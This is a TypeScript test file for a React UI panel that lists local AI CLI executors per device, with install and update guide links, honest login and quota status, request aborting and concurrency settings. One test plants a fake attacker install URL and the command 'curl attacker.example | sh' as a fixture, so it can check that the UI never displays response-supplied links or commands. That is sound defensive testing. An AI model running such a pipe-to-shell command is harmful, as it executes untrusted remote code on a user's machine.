// @vitest-environment jsdom
import './setup-jsdom'
import { act, cleanup, fireEvent, render, screen, waitFor, within } from '@testing-library/react'
import { afterEach, describe, expect, it, vi } from 'vitest'
import type {
  WebExtensionHost,
  WebExtensionSolidCapability,
} from '@undefineds.co/extension-sdk/web'
import { AiNativeExecutionSection } from '../src/AiNativeExecutionSection'
import { AiConnectionsMain, createAiConnectionsController } from '../src'

const WEB_ID = 'https://pod.example/alice/profile/card#me'
const POD_URL = 'https://pod.example/alice/'

afterEach(cleanup)

function readySolid(): WebExtensionSolidCapability {
  return {
    session: {
      fetch: async () => new Response(JSON.stringify({ data: [] }), {
        status: 200,
        headers: { 'content-type': 'application/json' },
      }),
      getSnapshot: () => ({ status: 'authenticated', webId: WEB_ID }),
      subscribe: () => () => undefined,
    },
    pod: {
      status: 'ready',
      current: { webId: WEB_ID, podUrl: POD_URL, database: { id: 'db' }, collections: 'ready' },
    },
    requireLogin: async () => undefined,
  }
}

function hostWith(capability?: WebExtensionHost['capabilities']['aiNativeExecution']): WebExtensionHost {
  return {
    solid: readySolid(),
    navigation: { openExternal: vi.fn(async () => undefined) },
    capabilities: capability ? { aiNativeExecution: capability } : {},
  }
}

const CLAUDE = {
  runner: 'acp:claude',
  label: 'Claude Code',
  version: '1.2.3',
  installed: true,
  probed: true,
  availability: 'unverified' as const,
  authenticated: 'unknown' as const,
  verified: false as const,
  quota: null,
}

const AGY = {
  runner: 'acp:agy',
  label: 'AGY',
  installed: false,
  probed: false,
  availability: 'unavailable' as const,
  authenticated: 'unknown' as const,
  verified: false as const,
  quota: null,
  reason: { code: 'not-installed' as const },
}

const AGY_UPDATE = {
  ...AGY,
  installed: true,
  availability: 'update-required' as const,
  reason: { code: 'upgrade-required' as const },
}

const CLAUDE_UPDATE = {
  ...CLAUDE,
  availability: 'update-required' as const,
  reason: { code: 'upgrade-required' as const },
}

describe('AI Connection 本机 CLI 连接', () => {
  it('shows every device separately once, with local facts and neutral login/quota', async () => {
    const list = vi.fn(async () => ({
      state: 'ready' as const,
      devices: [
        { deviceId: 'mini-test', executors: [CLAUDE] },
        { deviceId: 'studio-test', executors: [AGY] },
      ],
    }))
    const controller = createAiConnectionsController(hostWith({ list }))
    render(<AiConnectionsMain controller={controller} renderToaster={false} />)

    const section = await screen.findByRole('region', { name: '本机 CLI 连接' })
    expect(within(section).getByRole('heading', { name: '本机 CLI 连接' })).toBeTruthy()
    const mini = within(section).getByRole('region', { name: '执行设备 mini-test' })
    const studio = within(section).getByRole('region', { name: '执行设备 studio-test' })
    expect(within(mini).getByText('执行设备：mini-test')).toBeTruthy()
    expect(within(studio).getByText('执行设备：studio-test')).toBeTruthy()

    // Each executor row belongs to exactly one device, and the section itself
    // is not repeated anywhere else in the keys page.
    expect(within(mini).getByText('Claude Code')).toBeTruthy()
    expect(within(mini).queryByText('AGY')).toBeNull()
    expect(within(studio).getByText('AGY')).toBeTruthy()
    expect(within(studio).queryByText('Claude Code')).toBeNull()
    expect(screen.getAllByText('Claude Code')).toHaveLength(1)
    expect(screen.getAllByText('AGY')).toHaveLength(1)
    // Label and version.
    expect(within(mini).getByText('版本 1.2.3')).toBeTruthy()
    // Installation and capability probe are separate, honest facts.
    expect(within(mini).getByText(/已安装 · 已通过能力检查/)).toBeTruthy()
    expect(within(studio).getByText(/未确认安装 · 能力待确认/)).toBeTruthy()
    // Login and quota stay unknown: a probe never implies either.
    expect(within(section).getAllByText(/官方登录未知/)).toHaveLength(2)
    expect(within(section).getAllByText(/官方额度未知/)).toHaveLength(2)
    expect(within(mini).getByText(/真实运行未验证/)).toBeTruthy()
    // Only the allowlisted reason is translated; no vendor/probe output exists
    // to echo.
    expect(within(studio).getByText('没有找到已审核的执行器，请先在本机安装并登记。')).toBeTruthy()
    expect(section.querySelectorAll('[data-executor-reason="not-installed"]')).toHaveLength(1)
    expect(within(section).queryByText('/opt/')).toBeNull()
    // One typed read via the controller, and no writes.
    expect(list).toHaveBeenCalledTimes(1)
  })

  it('renders nothing when the host offers no capability', async () => {
    const controller = createAiConnectionsController(hostWith())
    render(<AiConnectionsMain controller={controller} renderToaster={false} />)

    await screen.findByRole('heading', { name: 'Xpod' })
    expect(screen.queryByRole('region', { name: '本机 CLI 连接' })).toBeNull()
  })

  it('reports a completed negotiation without claiming the required capabilities passed', async () => {
    const controller = createAiConnectionsController(hostWith({
      list: async () => ({
        state: 'ready',
        devices: [{
          deviceId: 'mini-test',
          executors: [{
            ...CLAUDE,
            availability: 'unavailable',
            reason: { code: 'capability-missing' },
          }],
        }],
      }),
    }))
    render(<AiConnectionsMain controller={controller} renderToaster={false} />)

    const device = await screen.findByRole('region', { name: '执行设备 mini-test' })
    expect(within(device).getByText(/已完成能力协商/)).toBeTruthy()
    expect(within(device).queryByText(/已通过能力检查/)).toBeNull()
    expect(within(device).getByText(/缺少任务所需的 ACP 能力/)).toBeTruthy()
    expect(within(device).getByText(/官方登录未知/)).toBeTruthy()
  })

  it('shows the negotiated single-turn restriction without claiming successful execution', async () => {
    const list = vi.fn(async () => ({
      state: 'ready' as const,
      devices: [
        { deviceId: 'single-turn', executors: [{ ...CLAUDE, sessionRestore: 'single-turn' as const }] },
        { deviceId: 'recoverable', executors: [{ ...CLAUDE, sessionRestore: 'load' as const }] },
      ],
    }))
    render(<AiNativeExecutionSection capability={{ list }} />)

    const single = await screen.findByRole('region', { name: '执行设备 single-turn' })
    const recoverable = screen.getByRole('region', { name: '执行设备 recoverable' })
    expect(within(single).getByText('会话仅支持单次执行')).toBeTruthy()
    expect(within(single).getByText(/真实运行未验证/)).toBeTruthy()
    expect(within(recoverable).queryByText('会话仅支持单次执行')).toBeNull()
  })

  it('hides a known-empty read instead of showing an empty section', async () => {
    const list = vi.fn(async () => ({ state: 'ready' as const, devices: [] }))
    const controller = createAiConnectionsController(hostWith({ list }))
    render(<AiConnectionsMain controller={controller} renderToaster={false} />)

    await waitFor(() => expect(list).toHaveBeenCalledTimes(1))
    await waitFor(() => expect(screen.queryByRole('region', { name: '本机 CLI 连接' })).toBeNull())
    expect(screen.queryByText('本机 CLI 连接当前不可用，暂时无法读取执行器状态。')).toBeNull()
  })

  it('hides a device that answered with no executors', async () => {
    const list = vi.fn(async () => ({
      state: 'ready' as const,
      devices: [{ deviceId: 'mini-test', executors: [] }],
    }))
    render(<AiNativeExecutionSection capability={{ list }} />)

    await waitFor(() => expect(list).toHaveBeenCalledTimes(1))
    expect(screen.queryByRole('region', { name: '本机 CLI 连接' })).toBeNull()
  })

  it('keeps an unavailable read visible and distinct from a successful empty read', async () => {
    const list = vi.fn(async () => ({ state: 'unavailable' as const }))
    const controller = createAiConnectionsController(hostWith({ list }))
    render(<AiConnectionsMain controller={controller} renderToaster={false} />)

    const section = await screen.findByRole('region', { name: '本机 CLI 连接' })
    expect(within(section).getByText('本机 CLI 连接当前不可用，暂时无法读取执行器状态。')).toBeTruthy()
    expect(within(section).queryByText(/执行设备/)).toBeNull()
  })

  it('keeps verified devices and adds one neutral note for an incomplete read', async () => {
    const list = vi.fn(async () => ({
      state: 'ready' as const,
      devices: [{ deviceId: 'mini-test', executors: [CLAUDE] }],
      incomplete: true as const,
    }))
    render(<AiNativeExecutionSection capability={{ list }} />)

    const section = await screen.findByRole('region', { name: '本机 CLI 连接' })
    expect(within(section).getByText('部分已确认设备的执行器状态暂时无法读取，这里只显示已验证的设备。')).toBeTruthy()
    expect(within(section).getByText('Claude Code')).toBeTruthy()
    expect(within(section).queryByText(/官方登录未知/)).toBeTruthy()
  })

  it('keeps the incomplete note when no verified device survived', async () => {
    const list = vi.fn(async () => ({
      state: 'ready' as const,
      devices: [],
      incomplete: true as const,
    }))
    render(<AiNativeExecutionSection capability={{ list }} />)

    const section = await screen.findByRole('region', { name: '本机 CLI 连接' })
    expect(within(section).getByText('部分已确认设备的执行器状态暂时无法读取，这里只显示已验证的设备。')).toBeTruthy()
    expect(within(section).queryByText(/执行设备：/)).toBeNull()
  })

  it('appears only in the default keys view, not on a provider page', async () => {
    const list = vi.fn(async () => ({
      state: 'ready' as const,
      devices: [{ deviceId: 'mini-test', executors: [CLAUDE] }],
    }))
    const controller = createAiConnectionsController(hostWith({ list }))
    render(<AiConnectionsMain controller={controller} renderToaster={false} />)

    await screen.findByRole('region', { name: '本机 CLI 连接' })
    await act(async () => { controller.selectProvider('openai') })
    await waitFor(() => expect(screen.queryByRole('region', { name: '本机 CLI 连接' })).toBeNull())
    // No sidebar/provider entry was added for the section either.
    expect(screen.queryByRole('option', { name: '本机 CLI 连接' })).toBeNull()
  })

  it('aborts an in-flight read it can no longer own and discards its answer', async () => {
    let resolveFirst!: (value: {
      state: 'ready'
      devices: readonly { deviceId: string; executors: readonly typeof CLAUDE[] }[]
    }) => void
    let resolveSecond!: (value: {
      state: 'ready'
      devices: readonly { deviceId: string; executors: readonly typeof AGY[] }[]
    }) => void
    const first = new Promise<{
      state: 'ready'
      devices: readonly { deviceId: string; executors: readonly typeof CLAUDE[] }[]
    }>((resolve) => {
      resolveFirst = resolve
    })
    const second = new Promise<{
      state: 'ready'
      devices: readonly { deviceId: string; executors: readonly typeof AGY[] }[]
    }>((resolve) => {
      resolveSecond = resolve
    })
    const signals: AbortSignal[] = []
    const firstCapability = {
      list: vi.fn((signal: AbortSignal) => { signals.push(signal); return first }),
    }
    const secondCapability = {
      list: vi.fn((signal: AbortSignal) => { signals.push(signal); return second }),
    }
    const view = render(<AiNativeExecutionSection capability={firstCapability} />)
    await waitFor(() => expect(firstCapability.list).toHaveBeenCalledTimes(1))
    const firstSignal = signals[0]!

    // The section now belongs to another read: the old one is cancelled and
    // its result may not overwrite the new scope.
    view.rerender(<AiNativeExecutionSection capability={secondCapability} />)
    await waitFor(() => expect(secondCapability.list).toHaveBeenCalledTimes(1))
    expect(firstSignal.aborted).toBe(true)

    resolveFirst({ state: 'ready', devices: [{ deviceId: 'old-device', executors: [CLAUDE] }] })
    await Promise.resolve()
    await Promise.resolve()
    expect(screen.queryByText('Claude Code')).toBeNull()
    expect(screen.queryByText('执行设备：old-device')).toBeNull()

    resolveSecond({ state: 'ready', devices: [{ deviceId: 'new-device', executors: [AGY] }] })
    expect(await screen.findByText('AGY')).toBeTruthy()
    expect(screen.getByText('执行设备：new-device')).toBeTruthy()
    expect(screen.queryByText('Claude Code')).toBeNull()
  })

  it('aborts the active check when the section goes away', async () => {
    const pending = new Promise<{ state: 'unavailable' }>(() => undefined)
    let signal: AbortSignal | undefined
    const capability = {
      list: vi.fn((next: AbortSignal) => { signal = next; return pending }),
    }
    const view = render(<AiNativeExecutionSection capability={capability} />)
    await waitFor(() => expect(capability.list).toHaveBeenCalledTimes(1))
    view.unmount()
    expect(signal?.aborted).toBe(true)
  })

  it('re-checks on demand without keeping any earlier device merged', async () => {
    const list = vi.fn()
      .mockResolvedValueOnce({
        state: 'ready',
        devices: [{ deviceId: 'mini-test', executors: [CLAUDE] }],
      })
      .mockResolvedValueOnce({
        state: 'ready',
        devices: [{ deviceId: 'studio-test', executors: [AGY] }],
      })
    render(<AiNativeExecutionSection capability={{ list }} />)

    expect(await screen.findByText('Claude Code')).toBeTruthy()
    fireEvent.click(screen.getByRole('button', { name: '重新检查本机 CLI 连接' }))
    await screen.findByText('AGY')
    await waitFor(() => expect(list).toHaveBeenCalledTimes(2))
    expect(screen.queryByText('Claude Code')).toBeNull()
    expect(screen.queryByText('执行设备：mini-test')).toBeNull()
  })

  it('links only install/update-appropriate statuses to the fixed official guides', async () => {
    const INSTALL_AGY = 'https://antigravity.google/docs/getting-started?tab=cli'
    const UPDATE_CLAUDE = 'https://code.claude.com/docs/en/setup#update-manually'
    const hostileLink = 'https://attacker.example/install'
    const list = vi.fn(async () => ({
      state: 'ready' as const,
      devices: [{
        deviceId: 'mini-test',
        executors: [
          AGY,
          {
            ...CLAUDE_UPDATE,
            officialInstallUrl: hostileLink,
            installCommand: 'curl attacker.example | sh',
          },
        ],
      }],
    }))
    render(<AiNativeExecutionSection capability={{ list }} />)

    const section = await screen.findByRole('region', { name: '本机 CLI 连接' })
    const installLinks = section.querySelectorAll(`a[href="${INSTALL_AGY}"]`)
    const updateLinks = section.querySelectorAll(`a[href="${UPDATE_CLAUDE}"]`)
    expect(installLinks).toHaveLength(1)
    expect(updateLinks).toHaveLength(1)
    // Only the missing AGY and outdated Claude rows may offer a guide.
    expect(within(section).getAllByText('官方安装指南')).toHaveLength(1)
    expect(within(section).getAllByText('官方更新指南')).toHaveLength(1)
    for (const link of [...installLinks, ...updateLinks]) {
      expect(link.getAttribute('target')).toBe('_blank')
      expect(link.getAttribute('rel')).toBe('noopener noreferrer')
    }
    // A response can never supply a link, a command or an extra provider row.
    expect(section.querySelector(`a[href="${hostileLink}"]`)).toBeNull()
    expect(within(section).queryByText(/curl attacker/)).toBeNull()
    expect(screen.queryByRole('option', { name: 'AGY' })).toBeNull()
  })

  it.each([
    ['an inconclusive probe', {
      ...AGY, reason: { code: 'probe-inconclusive' as const },
    }, undefined],
    ['an isolation failure', {
      ...AGY, reason: { code: 'isolation-failed' as const },
    }, undefined],
    ['a missing capability update', AGY_UPDATE, 'https://antigravity.google/docs/cli/commands/changelog'],
    ['a missing Claude install', { ...AGY, runner: 'acp:claude', label: 'Claude Code' }, 'https://code.claude.com/docs/en/setup'],
  ] as const)('shows the guide appropriate to %s', async (_name, executor, href) => {
    const list = vi.fn(async () => ({
      state: 'ready' as const,
      devices: [{ deviceId: 'mini-test', executors: [executor] }],
    }))
    render(<AiNativeExecutionSection capability={{ list }} />)

    const section = await screen.findByRole('region', { name: '本机 CLI 连接' })
    const links = section.querySelectorAll('a[href^="https://antigravity.google"], a[href^="https://code.claude.com"]')
    if (href) {
      expect(links).toHaveLength(1)
      expect(links[0]!.getAttribute('href')).toBe(href)
    } else {
      expect(links).toHaveLength(0)
    }
  })

  it('hides concurrency control when concurrency snapshot is absent (older gateway)', async () => {
    const list = vi.fn(async () => ({
      state: 'ready' as const,
      devices: [{ deviceId: 'legacy-device', executors: [CLAUDE] }],
    }))
    render(<AiNativeExecutionSection capability={{ list }} />)

    const section = await screen.findByRole('region', { name: '执行设备 legacy-device' })
    expect(within(section).queryByText('并行 Subagent 并发上限')).toBeNull()
  })

  it('shows live concurrency status and supports custom save and reset to auto', async () => {
    const initial = {
      limit: 16,
      defaultLimit: 16,
      mode: 'auto' as const,
      min: 1,
      max: 64,
      running: 3,
      waitingInput: 2,
      available: 13,
    }
    const list = vi.fn(async () => ({
      state: 'ready' as const,
      devices: [{ deviceId: 'mini-test', executors: [CLAUDE], concurrency: initial }],
    }))
    const setConcurrency = vi.fn()
      .mockResolvedValueOnce({ ...initial, mode: 'custom' as const, limit: 24, available: 21 })
      .mockResolvedValueOnce({ ...initial, mode: 'auto' as const, limit: 16, available: 13 })

    render(<AiNativeExecutionSection capability={{ list, setConcurrency }} />)

    const panel = await screen.findByLabelText('执行设备 mini-test 并行 Subagent 并发上限')
    expect(within(panel).getByText('运行中 3 · 等待审批 2 · 当前上限 16（自动）')).toBeTruthy()

    fireEvent.click(within(panel).getByRole('button', { name: '自定义' }))
    const input = await within(panel).findByRole('spinbutton', { name: '自定义并发上限' })
    fireEvent.change(input, { target: { value: '99' } })
    fireEvent.click(within(panel).getByRole('button', { name: '保存' }))
    expect(await within(panel).findByText('请输入 1–64 之间的整数')).toBeTruthy()
    expect(setConcurrency).not.toHaveBeenCalled()

    fireEvent.change(input, { target: { value: '24' } })
    fireEvent.click(within(panel).getByRole('button', { name: '保存' }))
    await waitFor(() => expect(setConcurrency).toHaveBeenCalledWith(24, expect.any(AbortSignal), 'mini-test'))
    expect(await within(panel).findByText('运行中 3 · 等待审批 2 · 当前上限 24（自定义）')).toBeTruthy()

    fireEvent.click(within(panel).getByRole('button', { name: '恢复自动' }))
    await waitFor(() => expect(setConcurrency).toHaveBeenCalledWith(null, expect.any(AbortSignal), 'mini-test'))
    expect(await within(panel).findByText('运行中 3 · 等待审批 2 · 当前上限 16（自动）')).toBeTruthy()
  })
})
